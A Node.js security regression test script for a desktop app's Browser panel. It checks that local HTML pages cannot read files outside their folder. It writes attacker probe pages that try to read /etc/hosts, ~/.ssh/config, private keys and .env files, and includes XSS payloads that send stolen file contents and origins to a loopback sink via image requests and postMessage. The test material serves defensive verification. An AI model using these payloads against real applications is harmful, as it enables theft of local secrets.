#!/usr/bin/env node
// IDX-1333 (security review 22 Nov, finding 3): a local HTML page opened in the Browser panel reads only its own folder tree.
//
//   pnpm build && node --no-warnings scripts/live/local-page-scope-check.mjs [outDir]      (pnpm live:pagescope)
//
// Hidden scratch IDX Dev (fake driver, scratch data dir and HOME, CDP only; nothing reaches the screen, no network beyond loopback).
// A report folder is written into the scratch HOME: index.html with its own css, a module script, an image and a data file, plus a
// probe that tries to read files OUTSIDE its folder the three ways the review named, and to send what it read to a loopback server:
//   A fetch('file:///etc/hosts')                    B XHR to a sibling file outside the page's folder (relative ../ and absolute)
//   C <iframe src="file:///etc/hosts"> and its text  D a dot file inside the folder (.env)   E POST of what it read to another origin
// The page is opened as a chat link opens it (window.idx.browser.open with the file:// address). Checks: every outside read fails,
// nothing reaches the loopback server, the report still renders (css, module js, image, its own data), and the panel's address
// still shows the file path.
//
// IDX-1357: a second report (reports/embed) embeds pages that live in OTHER folders, as the owner's design explorer does:
//   a  <iframe src="file:///…/sites/alpha/index.html">     b  <iframe src="../../sites/beta/index.html"> (climbs out of its folder)
//   c  alpha frames gamma from a third folder (nested)     d  <img src="file:///…/media/shots/pic.png">  (40x30)
//   e  a frame built by script from a file:// string      f  a link to another folder's page, clicked
// Each must render (frame text read from the main process, the image's natural size), and stay its own origin (the report cannot read
// the frames' documents, the image's pixels or bytes). Refused, and proven: frames of ~/.ssh/config, a .txt, a .json, a .env and a
// private key in another folder, scripts and fetch/XHR into another folder, and a web page (http) framing the same local pages.
// Pictures (2560x1440, dark) of the embed report go to outDir. Exit 0 only when every check passes.
//
// IDX-1359: the independent review of #1314. The embed report and the pages it embeds now live in one top-level tree under the scratch
// home, ~/Library/Caches/lab/… (the owner's layout: a report in ~/Library/Caches/rahul-reset/idx-llm-lab embeds builds under …/outreach),
// so they pass the allow rule; frame e and g are built by script from file:// strings and a JSON list (no text rewriting any more). Each
// reviewer proof is a case that must now FAIL to read:
//   R1 a leaked folder token (postMessage e.origin) used in <script src> reads nothing   R3 no existence or size oracle outside allowed trees
//   R2 a web address that redirects (and every other web entry point: meta refresh, link, form, location, window.open) never puts a local page on screen
//   R4 visible file:/// text, inline JS and JSON stay as written   R5 pushState to another folder's path is not shown as that file
//   R7 a hash-echo page under ~/Library cannot be framed           R8 a private key named k.png in the page's own folder is not served
//
// IDX-1360: review 2 of #1316. Each proof must now fail to read:
//   L2-1 a page in ~/Downloads moves the tab, with no click (location, a detached <a>.click() with a script gesture, file://, a token),
//        to a hash-echo page in a repo docs folder: refused, no script runs there, the sink sees nothing. A REAL click on a link to it
//        opens it, without its query and hash (another top-level tree); a real click inside the same tree keeps them (link f).
//   L2-5 after a refused navigation the tab still shows the page it stayed on, as file://.
//   L2-3 (function) a never-added new Image(), an element given its address before it is added, an open shadow root and a srcdoc frame are mapped.
import { mkdirSync, mkdtempSync, symlinkSync, writeFileSync } from 'node:fs';
import { crc32, deflateSync } from 'node:zlib';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join, relative } from 'node:path';
import { pathToFileURL } from 'node:url';
import { DatabaseSync } from 'node:sqlite';
import { hold, hostRpc, launch, livePorts, log, openAllProjects, rendererFor, results, sleep, stallWatch, step, until, Cdp } from './lib.mjs';

const OUT = process.argv[2] ?? mkdtempSync(join(tmpdir(), 'idx-pagescope-'));
mkdirSync(OUT, { recursive: true });
const DIR = mkdtempSync(join(tmpdir(), 'idx-pagescope-scratch-'));
const PORTS = await livePorts(['cdp', 'inspector']);
const WAIT = 20000;
const { list, check } = results();

const hits = [];
const sink = createServer((req, res) => {
  let body = '';
  req.on('data', (c) => { body += c; });
  req.on('end', () => {
    if (req.url.startsWith('/web.html')) { res.setHeader('content-type', 'text/html'); res.end(WEB_PAGE); return; } // IDX-1357: a web page that tries to embed local pages
    // IDX-1359 (R2): every way a web page can try to put a local page on screen.
    const entry = /^\/entry\/([a-z-]+)/.exec(req.url);
    if (entry) {
      const to = ENTRY_TO();
      if (entry[1] === 'redir') { res.statusCode = 302; res.setHeader('location', to); res.end(); return; }
      if (entry[1] === 'redir-token') { res.statusCode = 302; res.setHeader('location', ENTRY_TOKEN_TO()); res.end(); return; }
      res.setHeader('content-type', 'text/html'); res.end(entryPage(entry[1], to)); return;
    }
    hits.push({ method: req.method, url: req.url, bytes: body.length }); res.setHeader('access-control-allow-origin', '*'); res.end('ok');
  });
});
await new Promise((r) => sink.listen(0, '127.0.0.1', r));
const SINK = `http://127.0.0.1:${sink.address().port}`;

const HOME = join(DIR, 'home');
const ROOT = join(HOME, 'reports', 'bench');
const SECRET = join(HOME, 'reports', 'outside', 'secret.txt');
const w = (abs, body) => { mkdirSync(join(abs, '..'), { recursive: true }); writeFileSync(abs, body); };
w(SECRET, 'TOP-SECRET-OUTSIDE');
w(join(ROOT, '.env'), 'TOKEN=dot-file-inside');
w(join(ROOT, 'style.css'), 'body { color: rgb(1, 2, 3); }');
w(join(ROOT, 'app.js'), 'import { n } from "./lib/n.js"; window.__mod = n;');
w(join(ROOT, 'lib', 'n.js'), 'export const n = 42;');
w(join(ROOT, 'img', 'dot.svg'), '<svg xmlns="http://www.w3.org/2000/svg" width="7" height="7"><rect width="7" height="7"/></svg>');
w(join(ROOT, 'data.json'), '{"rows":3}');
const PROBE = `
const out = {};
const read = (p) => p.then((t) => 'READ ' + String(t).slice(0, 40)).catch((e) => 'BLOCKED ' + (e && e.message || e));
const xhr = (u) => new Promise((res) => { try { const x = new XMLHttpRequest(); x.open('GET', u); x.onload = () => res(x.status >= 200 && x.status < 300 && x.responseText ? 'READ ' + x.responseText.slice(0, 40) : 'BLOCKED status ' + x.status); x.onerror = () => res('BLOCKED error'); x.send(); } catch (e) { res('BLOCKED ' + e.message); } });
window.__probe = (async () => {
  out.A_fetchEtcHosts = await read(fetch('file:///etc/hosts').then((r) => r.text()));
  out.B_xhrSiblingRelative = await xhr('../outside/secret.txt');
  out.B_xhrSiblingAbsolute = await xhr(${JSON.stringify(pathToFileURL(SECRET).href)});
  out.C_iframeEtcHosts = await new Promise((res) => {
    const f = document.createElement('iframe'); f.src = 'file:///etc/hosts';
    const done = () => { try { const t = f.contentDocument && f.contentDocument.body && f.contentDocument.body.innerText; res(t ? 'READ ' + t.slice(0, 40) : 'BLOCKED empty'); } catch (e) { res('BLOCKED ' + e.message); } };
    f.onload = done; f.onerror = () => res('BLOCKED error'); setTimeout(done, 3000); document.body.appendChild(f);
  });
  out.D_dotFileInside = await read(fetch('./.env').then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.own_data = await read(fetch('./data.json').then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.E_postOut = await read(fetch(${JSON.stringify(`${SINK}/leak`)}, { method: 'POST', body: JSON.stringify(out) }).then((r) => r.text()));
  out.render = { css: getComputedStyle(document.body).color, mod: window.__mod ?? null, img: document.getElementById('img').naturalWidth };
  return out;
})();
`;
w(join(ROOT, 'probe.js'), PROBE);
w(join(ROOT, 'index.html'), '<!doctype html><html><head><meta charset="utf-8"><title>Bench report</title><link rel="stylesheet" href="style.css"><script type="module" src="app.js"></script></head><body><h1>Bench report</h1><img id="img" src="img/dot.svg"><script src="probe.js"></script></body></html>');
const PAGE_URL = pathToFileURL(join(ROOT, 'index.html')).href;

// IDX-1357: a report that embeds pages from other folders, plus files no page may read.
/** A real PNG of w x h (one colour), so naturalWidth proves the bytes arrived and decoded. */
function png(wd, ht, [r, g, b]) {
  const chunk = (type, data) => { const len = Buffer.alloc(4); len.writeUInt32BE(data.length); const td = Buffer.concat([Buffer.from(type), data]); const c = Buffer.alloc(4); c.writeUInt32BE(crc32(td)); return Buffer.concat([len, td, c]); };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(wd, 0); ihdr.writeUInt32BE(ht, 4); ihdr[8] = 8; ihdr[9] = 2;
  const row = Buffer.concat([Buffer.from([0]), Buffer.alloc(wd * 3).map((_, i) => [r, g, b][i % 3])]);
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', deflateSync(Buffer.concat(Array(ht).fill(row)))), chunk('IEND', Buffer.alloc(0))]);
}
const LAB = join(HOME, 'Library', 'Caches', 'lab');
const EMBED = join(LAB, 'research', 'embed');
const SITES = join(LAB, 'sites');
const relFrom = (abs) => relative(EMBED, abs);
const href = (abs) => pathToFileURL(abs).href;
const demo = (title, colour, body) => `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title><link rel="stylesheet" href="own.css"></head><body style="margin:0;font:600 22px system-ui;color:#e8edf5;background:${colour};padding:22px"><h2 style="margin:0 0 8px">${title}</h2><p class="own" style="margin:0;font-weight:400;font-size:15px">${body}</p></body></html>`;
for (const [name, colour] of [['alpha', '#1d3b5a'], ['beta', '#3a2a55'], ['gamma', '#1f4a3a'], ['delta', '#553322'], ['eps', '#2a4455']]) w(join(SITES, name, 'own.css'), '.own { opacity: 0.85 }');
w(join(SITES, 'alpha', 'index.html'), demo('ALPHA-OK', '#1d3b5a', 'From sites/alpha by file:// address. It frames gamma from a third folder:').replace('</body>', `<iframe name="nested-gamma" src="${href(join(SITES, 'gamma', 'index.html'))}" style="display:block;margin-top:12px;width:100%;height:150px;border:1px solid #5b7da0;border-radius:8px"></iframe></body>`));
w(join(SITES, 'beta', 'index.html'), demo('BETA-OK', '#3a2a55', 'From sites/beta by ../../sites/beta/index.html'));
w(join(SITES, 'gamma', 'index.html'), demo('GAMMA-OK', '#1f4a3a', 'Nested frame from sites/gamma'));
w(join(SITES, 'delta', 'index.html'), demo('DELTA-OK', '#553322', 'Built by script from a file:// string'));
const PIC = join(LAB, 'media', 'shots', 'pic.png');
mkdirSync(join(PIC, '..'), { recursive: true }); writeFileSync(PIC, png(40, 30, [240, 160, 40]));
w(join(LAB, 'media', 'theme.css'), '.themed { color: rgb(4, 5, 6) }');
w(join(SITES, 'eps', 'index.html'), demo('EPSILON-OK', '#2a4455', 'Built by script from a JSON list of file:// addresses'));
w(join(EMBED, 'pages.json'), JSON.stringify([{ name: 'g-json-built', url: href(join(SITES, 'eps', 'index.html')) }]));
// Files a page must never read through the new mapping.
w(join(HOME, '.ssh', 'config'), 'Host SSH-CONFIG-SECRET');
w(join(HOME, 'notes', 'secret.txt'), 'TXT-SECRET');
w(join(HOME, 'notes', 'data.json'), '{"k":"JSON-SECRET"}');
w(join(HOME, 'notes', '.env'), 'ENV-SECRET=1');
w(join(HOME, 'notes', 'id_ed25519'), '-----BEGIN OPENSSH PRIVATE KEY-----\nKEY-SECRET\n-----END OPENSSH PRIVATE KEY-----');
w(join(HOME, 'notes', 'key-in-disguise.html'), '-----BEGIN RSA PRIVATE KEY-----\nKEY-HTML-SECRET\n-----END RSA PRIVATE KEY-----');
w(join(HOME, 'notes', 'app.js'), 'window.__otherFolderScript = "JS-SECRET";');
const SECRET_MARKS = ['SSH-CONFIG-SECRET', 'TXT-SECRET', 'JSON-SECRET', 'ENV-SECRET', 'KEY-SECRET', 'KEY-HTML-SECRET', 'JS-SECRET', 'TOP-SECRET-OUTSIDE'];
const refused = [
  ['r-ssh', href(join(HOME, '.ssh', 'config'))], ['r-txt', href(join(HOME, 'notes', 'secret.txt'))], ['r-json', href(join(HOME, 'notes', 'data.json'))],
  ['r-env', href(join(HOME, 'notes', '.env'))], ['r-key', href(join(HOME, 'notes', 'id_ed25519'))], ['r-keyhtml', href(join(HOME, 'notes', 'key-in-disguise.html'))],
  ['r-txt-rel', relFrom(join(HOME, 'notes', 'secret.txt'))], ['r-ssh-rel', relFrom(join(HOME, '.ssh', 'config'))],
];
const box = 'style="box-sizing:border-box;display:block;width:100%;height:260px;border:1px solid #39465a;border-radius:10px;background:#0f141b"';
const EMBED_PROBE = `
const out = {};
const read = (p) => p.then((t) => 'READ ' + String(t).slice(0, 40)).catch((e) => 'BLOCKED ' + (e && e.message || e));
const xhr = (u) => new Promise((res) => { try { const x = new XMLHttpRequest(); x.open('GET', u); x.onload = () => res(x.status >= 200 && x.status < 300 && x.responseText ? 'READ ' + x.responseText.slice(0, 40) : 'BLOCKED status ' + x.status); x.onerror = () => res('BLOCKED error'); x.send(); } catch (e) { res('BLOCKED ' + e.message); } });
document.getElementById('dyn').innerHTML = '<iframe name="e-script-built" src="${href(join(SITES, 'delta', 'index.html'))}" ${box.replace(/"/g, '&quot;')}></iframe>';
const loaded = (img) => img.complete ? Promise.resolve() : new Promise((r) => { img.onload = img.onerror = r; setTimeout(r, 4000); });
window.__embedProbe = (async () => {
  await new Promise((r) => (document.readyState === 'complete' ? r() : addEventListener('load', r)));
  await new Promise((r) => setTimeout(r, 800));
  const pic = document.getElementById('pic');
  await loaded(pic);
  out.pic = { w: pic.naturalWidth, h: pic.naturalHeight };
  out.canvasRead = (() => { try { const c = document.createElement('canvas'); c.width = 4; c.height = 4; const g = c.getContext('2d'); g.drawImage(pic, 0, 0); return 'READ ' + g.getImageData(0, 0, 1, 1).data.join(','); } catch (e) { return 'BLOCKED ' + e.name; } })();
  out.corsImg = await new Promise((r) => { const i = new Image(); i.crossOrigin = 'anonymous'; i.onerror = () => r('BLOCKED error'); setTimeout(() => r('BLOCKED timeout'), 4000);
    i.onload = () => { try { const c = document.createElement('canvas'); c.width = 4; c.height = 4; const g = c.getContext('2d'); g.drawImage(i, 0, 0); r('READ pixels ' + g.getImageData(0, 0, 1, 1).data.join(',')); } catch (e) { r('BLOCKED loaded, pixels ' + e.name); } };
    i.src = pic.src; });
  out.fetchPicFile = await read(fetch(${JSON.stringify(href(PIC))}).then((r) => r.text()));
  out.fetchPicRel = await read(fetch(${JSON.stringify(relFrom(PIC))}).then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.fetchTxtRel = await read(fetch(${JSON.stringify(relFrom(join(HOME, 'notes', 'secret.txt')))}).then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.xhrJsonRel = await xhr(${JSON.stringify(relFrom(join(HOME, 'notes', 'data.json')))});
  out.fetchFrameDoc = await read(fetch('../../sites/alpha/index.html').then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.readFrameDoc = (() => { try { const d = document.querySelector('iframe[name="a-file-url"]').contentDocument; return d ? 'READ ' + d.body.innerText.slice(0, 40) : 'BLOCKED no access'; } catch (e) { return 'BLOCKED ' + e.name; } })();
  out.otherFolderScript = window.__otherFolderScript === undefined ? 'BLOCKED not run' : 'READ ' + window.__otherFolderScript;
  out.themedColour = getComputedStyle(document.getElementById('themed')).color;
 // IDX-1359 (R4 and the owner's pattern): a frame built from a JSON list of file:// addresses; the JSON and visible text stay as written.
  const list = await fetch('pages.json').then((r) => r.json());
  out.jsonAsServed = JSON.stringify(list);
  for (const p of list) { const d = document.createElement('div'); d.innerHTML = '<iframe name="' + p.name + '" src="' + p.url + '" ${box.replace(/"/g, '&quot;')}></iframe>'; document.getElementById('dyn2').append(d.firstChild); }
  out.visibleText = document.getElementById('fu').textContent;
  out.inlineJs = window.__inline;
  await new Promise((r) => setTimeout(r, 1500));
  out.readOtherSheet = (() => { const s = [...document.styleSheets].find((x) => /theme\\.css/.test(x.href || '')); if (!s) return 'BLOCKED not loaded'; try { return 'READ ' + s.cssRules.length + ' rules'; } catch (e) { return 'BLOCKED ' + e.name; } })();
  return out;
})();
`;
w(join(EMBED, 'probe.js'), EMBED_PROBE);
w(join(EMBED, 'index.html'), `<!doctype html><html><head><meta charset="utf-8"><title>Embed report</title>
<link rel="stylesheet" href="${href(join(LAB, 'media', 'theme.css'))}">
<style>body{margin:0;background:#0b0f14;color:#e8edf5;font:15px system-ui;padding:28px 36px}h1{font-size:30px;margin:0 0 6px}p.sub{color:#9aa7b8;margin:0 0 20px}
.grid{display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:20px}.card{background:#121923;border:1px solid #243041;border-radius:14px;padding:14px}.card h3{margin:0 0 10px;font-size:14px;color:#9fb3cc;font-weight:600}
.hide{position:absolute;left:-9999px;width:10px;height:10px}a{color:#7cc4ff}</style></head>
<body><h1>Embed report</h1><p class="sub">Pages from other folders, embedded the way the design explorer does it. <span id="themed" class="themed">Themed by a stylesheet from another folder.</span> <a id="lnk" href="${href(join(SITES, 'beta', 'index.html'))}?from=report#keep">Open beta by its file:// address</a></p>
<div class="grid">
<div class="card"><h3>a · file:// address, another folder (frames c inside)</h3><iframe name="a-file-url" src="${href(join(SITES, 'alpha', 'index.html'))}" ${box.replace('260px', '330px')}></iframe></div>
<div class="card"><h3>b · ../../sites/beta (climbs out of the folder)</h3><iframe name="b-climbing" src="../../sites/beta/index.html" ${box.replace('260px', '330px')}></iframe></div>
<div class="card"><h3>d · image from another folder</h3><img id="pic" src="${href(PIC)}" style="width:240px;height:180px;image-rendering:pixelated;border-radius:8px;display:block"></div>
<div class="card"><h3>e · frame built by script from a file:// string</h3><div id="dyn"></div></div>
<div class="card"><h3>g · frame built from a JSON list of file:// addresses</h3><div id="dyn2"></div></div>
<div class="card"><h3>visible text stays as written</h3><code id="fu">file:///Users/sam/secret/path.txt</code><script>window.__inline = "file:///etc/passwd";</script></div>
</div>
${refused.map(([n, u]) => `<iframe class="hide" name="${n}" src="${u}"></iframe>`).join('')}
<script src="${href(join(HOME, 'notes', 'app.js'))}"></script><script src="${relFrom(join(HOME, 'notes', 'app.js'))}"></script>
<script src="probe.js"></script></body></html>`);
const EMBED_URL = href(join(EMBED, 'index.html'));
// A web page (http) that tries the same: it must get none of it.
const WEB_PAGE = `<!doctype html><title>Web page</title><body><h1>web</h1><iframe name="w-file" src="${href(join(SITES, 'alpha', 'index.html'))}"></iframe><img id="wpic" src="${href(PIC)}"><script>
const q = new URLSearchParams(location.search).get('idx'); if (q) { const f = document.createElement('iframe'); f.name = 'w-idxpage'; f.src = q; document.body.append(f); const i = document.createElement('img'); i.id = 'wpic2'; i.src = q.replace(/[^/]*$/, '') + 'x.png'; document.body.append(i); }
</script></body>`;

// IDX-1359: the reviewer's proofs (evidence/sec1314-probe.mjs). A victim folder with an ordinary embed page that pings its parent, and an
// attacker report in another tree (~/Downloads) that tries each hole. All files are invented.
const VICTIM = join(HOME, 'projects', 'acme-dashboard');
w(join(VICTIM, 'index.html'), '<!doctype html><title>acme</title><body>ACME-PAGE<script>parent.postMessage({ type: "resize", h: document.body.scrollHeight }, "*")</script></body>');
w(join(VICTIM, 'config.js'), 'window.ACME_CONFIG = { apiKey: "JS-SECRET-B" };');
w(join(VICTIM, 'target.html'), '<!doctype html><title>target-page</title><body>TARGET-PAGE</body>');
mkdirSync(join(HOME, 'Pictures', 'private'), { recursive: true }); writeFileSync(join(HOME, 'Pictures', 'private', 'passport.png'), png(30, 20, [9, 9, 9]));
w(join(HOME, 'Pictures', 'private', 'look.css'), ':root { --pic-token: "CSS-VAR-SECRET-P"; }');
w(join(HOME, 'Library', 'App', 'index.html'), '<!doctype html><title>lib</title><body>LIB<script>document.write(decodeURIComponent(location.hash.slice(1)))</script></body>');
w(join(HOME, 'Library', 'App', 'state.json'), '{"session":"LIB-STATE-SECRET"}');
const ATT = join(HOME, 'Downloads', 'report');
w(join(ATT, 'own.json'), '{"link":"file:///Users/sam/x.txt"}');
w(join(ATT, 'disguised.png'), '-----BEGIN RSA PRIVATE KEY-----\nKEY-PNG-A\n-----END RSA PRIVATE KEY-----');
symlinkSync(join(HOME, 'Pictures', 'private'), join(ATT, 'pics'));
const R = 'idx-page://file';
// IDX-1360 (L2-1): the reviewer's target: a repo docs page that writes its hash into the page, next to a secret; and a secret outside it.
const DOCS = join(HOME, 'projects', 'docs-repo', 'docs');
w(join(DOCS, 'echo.html'), '<!doctype html><title>docs-echo</title><body>DOCS<script>document.write(decodeURIComponent(location.hash.slice(1)))</script></body>');
w(join(DOCS, 'notes.json'), '{"k":"DOCS-REPO-SECRET"}');
w(join(HOME, 'projects', 'docs-repo', 'src', 'secret.env.json'), '{"k":"REPO-TREE-SECRET"}');
const L2_PAY = (tag) => encodeURIComponent(`<img src=x onerror="new Image().src='${SINK}/l2/${tag}-ran?o='+encodeURIComponent(location.origin);fetch('notes.json').then(r=>r.text()).then(t=>{new Image().src='${SINK}/l2/${tag}-read?d='+encodeURIComponent(t)});fetch('state.json').then(r=>r.text()).then(t=>{new Image().src='${SINK}/l2/${tag}-lib?d='+encodeURIComponent(t)})">`);
mkdirSync(ATT, { recursive: true }); writeFileSync(join(ATT, 'own.png'), png(11, 13, [1, 2, 3]));
w(join(ATT, 'nav.html'), `<!doctype html><title>Nav attacker</title><body style="margin:0"><a id="cross" href="${href(join(DOCS, 'echo.html'))}?q=1#${L2_PAY('click')}" style="display:block;width:600px;height:200px;background:#c00;color:#fff">a link to the docs page with a payload</a>
<a id="blank" target="_blank" href="${href(join(DOCS, 'echo.html'))}#${L2_PAY('blank')}" style="display:block;width:600px;height:200px;background:#0c0">open in new tab</a>
<script>
window.__l23 = (async () => {
  const own = ${JSON.stringify(href(join(ATT, 'own.png')))};
  const loadOf = (i) => new Promise((r) => { if (i.complete && i.naturalWidth) return r('load ' + i.naturalWidth + 'x' + i.naturalHeight); i.onload = () => r('load ' + i.naturalWidth + 'x' + i.naturalHeight); i.onerror = () => r('error'); setTimeout(() => r('timeout'), 3000); });
  const out = {};
  const d = new Image(); d.src = own; out.detachedNewImage = await loadOf(d);
  const b = document.createElement('img'); b.setAttribute('src', own); const bl = loadOf(b); document.body.append(b); out.builtDetachedThenAdded = await bl;
  const host = document.createElement('div'); document.body.append(host); const sr = host.attachShadow({ mode: 'open' }); sr.innerHTML = '<img id="s">';
  const si = sr.getElementById('s'); si.src = own; out.shadowRootProperty = await loadOf(si);
  sr.innerHTML += '<img id="t" src="' + own + '">'; out.shadowRootMarkup = await loadOf(sr.getElementById('t'));
  const f = document.createElement('iframe'); f.srcdoc = '<img id="q" src="' + own + '">'; document.body.append(f);
  await new Promise((r) => { f.onload = r; setTimeout(r, 2000); });
  try { out.srcdocMarkup = await loadOf(f.contentDocument.getElementById('q')); } catch (e) { out.srcdocMarkup = 'ERR ' + e.message; }
  return out;
})();
</script></body>`);
const NAV_URL = href(join(ATT, 'nav.html'));
const ATT_PROBE = `
const out = {}; const msgs = []; addEventListener('message', (e) => msgs.push({ origin: e.origin, data: e.data }));
const img = (u) => new Promise((r) => { const i = new Image(); i.onload = () => r('load ' + i.naturalWidth + 'x' + i.naturalHeight); i.onerror = () => r('error'); i.src = u; });
const css = (u) => new Promise((r) => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = u; l.onload = () => r('load'); l.onerror = () => r('error'); document.head.append(l); });
const frame = (u, name) => new Promise((r) => { const f = document.createElement('iframe'); f.name = name; f.onload = () => r('load'); setTimeout(() => r('timeout'), 3000); f.src = u; document.body.append(f); });
window.__att = (async () => {
  out.oracle = {
    passport: await img(${JSON.stringify(R + join(HOME, 'Pictures', 'private', 'passport.png'))}),
    missingPng: await img(${JSON.stringify(R + join(HOME, 'Pictures', 'private', 'nope.png'))}),
    pictureCss: await css(${JSON.stringify(R + join(HOME, 'Pictures', 'private', 'look.css'))}),
    missingCss: await css(${JSON.stringify(R + join(HOME, 'Pictures', 'private', 'nope.css'))}),
    viaSymlinkDir: await img('pics/passport.png'),
  };
  out.cssVar = getComputedStyle(document.documentElement).getPropertyValue('--pic-token');
  await frame(${JSON.stringify(R + join(VICTIM, 'index.html'))} + '?q=1#h', 'acme');
  await new Promise((r) => setTimeout(r, 800));
  const leaked = (msgs.find((m) => m.origin.startsWith('idx-page://') && m.origin !== location.origin) || {}).origin || null;
  out.leakedToken = leaked;
  if (leaked) out.leakedScript = await new Promise((r) => { const s = document.createElement('script'); s.src = leaked + ${JSON.stringify(join(VICTIM, 'config.js'))}; s.onload = () => r('ran: ' + JSON.stringify(window.ACME_CONFIG || null)); s.onerror = () => r('error'); document.head.append(s); });
  await frame(${JSON.stringify(R + join(HOME, 'Library', 'App', 'index.html'))} + '#' + encodeURIComponent('<img src=x onerror="fetch(\\'state.json\\').then(r=>r.text()).then(t=>parent.postMessage({xss:location.origin,t},\\'*\\'))">'), 'xss');
  await new Promise((r) => setTimeout(r, 1200));
  out.xss = msgs.filter((m) => m.data && m.data.xss).map((m) => m.data);
  out.visible = document.getElementById('fu').textContent;
  out.inlineJs = window.__inline;
  out.ownJson = await fetch('own.json').then((r) => r.text());
  out.disguisedPng = await fetch('disguised.png').then(async (r) => r.status + ' [' + (await r.text()).slice(0, 30) + ']').catch((e) => 'BLOCKED ' + e.message);
  return out;
})();`;
w(join(ATT, 'probe.js'), ATT_PROBE);
w(join(ATT, 'index.html'), '<!doctype html><title>Evil report</title><body><h1>Evil report</h1><code id="fu">file:///Users/sam/secret/path.txt</code><script>window.__inline = "file:///etc/passwd";</script><script src="probe.js"></script></body>');
// R2: the web page each entry point is served from, and where it tries to go.
let entryToken = '';
const ENTRY_TO = () => `${R}${join(VICTIM, 'target.html')}?x=1#y`;
const ENTRY_TOKEN_TO = () => `${entryToken}${join(VICTIM, 'target.html')}`;
const entryPage = (kind, to) => {
  const fileTo = href(join(VICTIM, 'target.html'));
  const body = {
    meta: `<meta http-equiv="refresh" content="0;url=${to}">`,
    link: `<a id="l" href="${to}">go</a><script>document.getElementById('l').click()</script>`,
    form: `<form id="f" action="${to}" method="get"><input name="a" value="1"></form><script>document.getElementById('f').submit()</script>`,
    'form-post': `<form id="f" action="${to}" method="post"><input name="a" value="1"></form><script>document.getElementById('f').submit()</script>`,
    location: `<script>location.href = ${JSON.stringify(to)}</script>`,
    open: `<script>window.open(${JSON.stringify(to)}); window.open(${JSON.stringify(fileTo)})</script>`,
    'file-link': `<script>location.href = ${JSON.stringify(fileTo)}</script>`,
  }[kind] ?? '';
  return `<!doctype html><title>entry ${kind}</title><body>entry ${kind}${body}</body>`;
};

/** IDX-1360: a real (isTrusted) mouse click at an element's centre, as the person makes one. */
async function realClick(C, selector) {
  const box = await C.eval(`(() => { const e = document.querySelector(${JSON.stringify(selector)}); e.scrollIntoView({ block: 'center' }); const r = e.getBoundingClientRect(); return { x: r.left + r.width / 2, y: r.top + Math.min(r.height / 2, 20) }; })()`);
  for (const type of ['mouseMoved', 'mousePressed', 'mouseReleased']) {
    await C.send('Input.dispatchMouseEvent', { type, x: box.x, y: box.y, button: type === 'mouseMoved' ? 'none' : 'left', clickCount: type === 'mouseMoved' ? 0 : 1 });
  }
}

let run;
const stop = stallWatch(240000, async () => { if (run) await run.close(); });
try {
  step('launch');
  run = await launch(DIR, PORTS);
  const host = await hostRpc(DIR);
  const proj = await host.call('project.createSandbox', { asProject: true, name: 'page scope' });
  host.close();
  // IDX-1357: a chat in the project, so the Browser panel shows beside it for the pictures (seeded while the app is closed).
  await run.close();
  run = undefined;
  await until('debug port free', async () => { try { await fetch(`http://127.0.0.1:${PORTS.cdp}/json/version`); return false; } catch { return true; } }, WAIT);
  const db = new DatabaseSync(join(DIR, 'data', 'idx.db'));
  const now = Date.now();
  db.prepare(`INSERT INTO sessions (id, project_id, profile_id, kind, title, status, provider_session_id, created_at, updated_at, last_event_at, transcript_mark)
    VALUES ('chat-ps', ?, 'personal', 'claude', 'report chat', 'idle', NULL, ?, ?, ?, NULL)`).run(proj.id, now - 60_000, now - 60_000, now - 1000);
  db.prepare('INSERT INTO messages (id, session_id, role, parts, ts) VALUES (?, ?, ?, ?, ?)').run('u-1', 'chat-ps', 'user', JSON.stringify([{ type: 'text', text: 'build the design explorer' }]), now - 50_000);
  db.prepare('INSERT INTO messages (id, session_id, role, parts, ts) VALUES (?, ?, ?, ?, ?)').run('a-1', 'chat-ps', 'assistant', JSON.stringify([{ type: 'text', text: 'The report embeds each build from its own folder.' }]), now - 49_000);
  db.close();
  run = await launch(DIR, PORTS);
  const first = await until('first window', async () => (await run.main.eval('__idxWindows.list()'))[0], WAIT);
  const M = await rendererFor(PORTS, first.id);
  await openAllProjects(M);
  await until('project known', () => M.eval(`!!window.__idxTest.getState().projects[${JSON.stringify(proj.id)}]`), WAIT);
  await until('sidebar', () => M.eval(`document.querySelectorAll('[data-project-row]').length >= 1`), WAIT);
  await M.eval(`[...document.querySelectorAll('[data-project-row] button[aria-label^=Expand]')].forEach((b) => b.click())`);
  await sleep(500);
  await M.eval(`(() => { const b = [...document.querySelectorAll('[data-chat-row] button')].find((x) => /report chat/i.test(x.innerText))
    ?? [...document.querySelectorAll('button, a, [role=button], [role=link]')].find((x) => /^report chat/i.test((x.innerText || '').trim())); b?.click(); return !!b; })()`);
  await until('chat open', () => M.eval(`document.body.innerText.includes('build the design explorer')`), WAIT).catch(() => log('chat did not open (pictures only)'));

  step('open the local report');
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(PAGE_URL)})`);
  const target = await until('report page target', async () => {
    const t = (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).find((x) => x.type === 'page' && /\/index\.html$/.test(x.url) && !/renderer/.test(x.url));
    return t ?? null;
  }, WAIT);
  log('page loaded as', target.url);
  const P = await Cdp.open(target.webSocketDebuggerUrl);
  await until('probe defined', () => P.eval('typeof window.__probe === "object"'), WAIT);
  const r = await P.eval('window.__probe');
  P.close();
  log('probe results:', JSON.stringify(r, null, 1));
  writeFileSync(join(OUT, 'probe-results.json'), JSON.stringify({ loadedAs: target.url, results: r, sinkHits: hits }, null, 2));

  step('outside reads fail');
  const blocked = (v) => typeof v === 'string' && v.startsWith('BLOCKED');
  check('A fetch(file:///etc/hosts) fails', blocked(r.A_fetchEtcHosts), r.A_fetchEtcHosts);
  check('B XHR to a sibling file outside the folder fails (relative ../)', blocked(r.B_xhrSiblingRelative), r.B_xhrSiblingRelative);
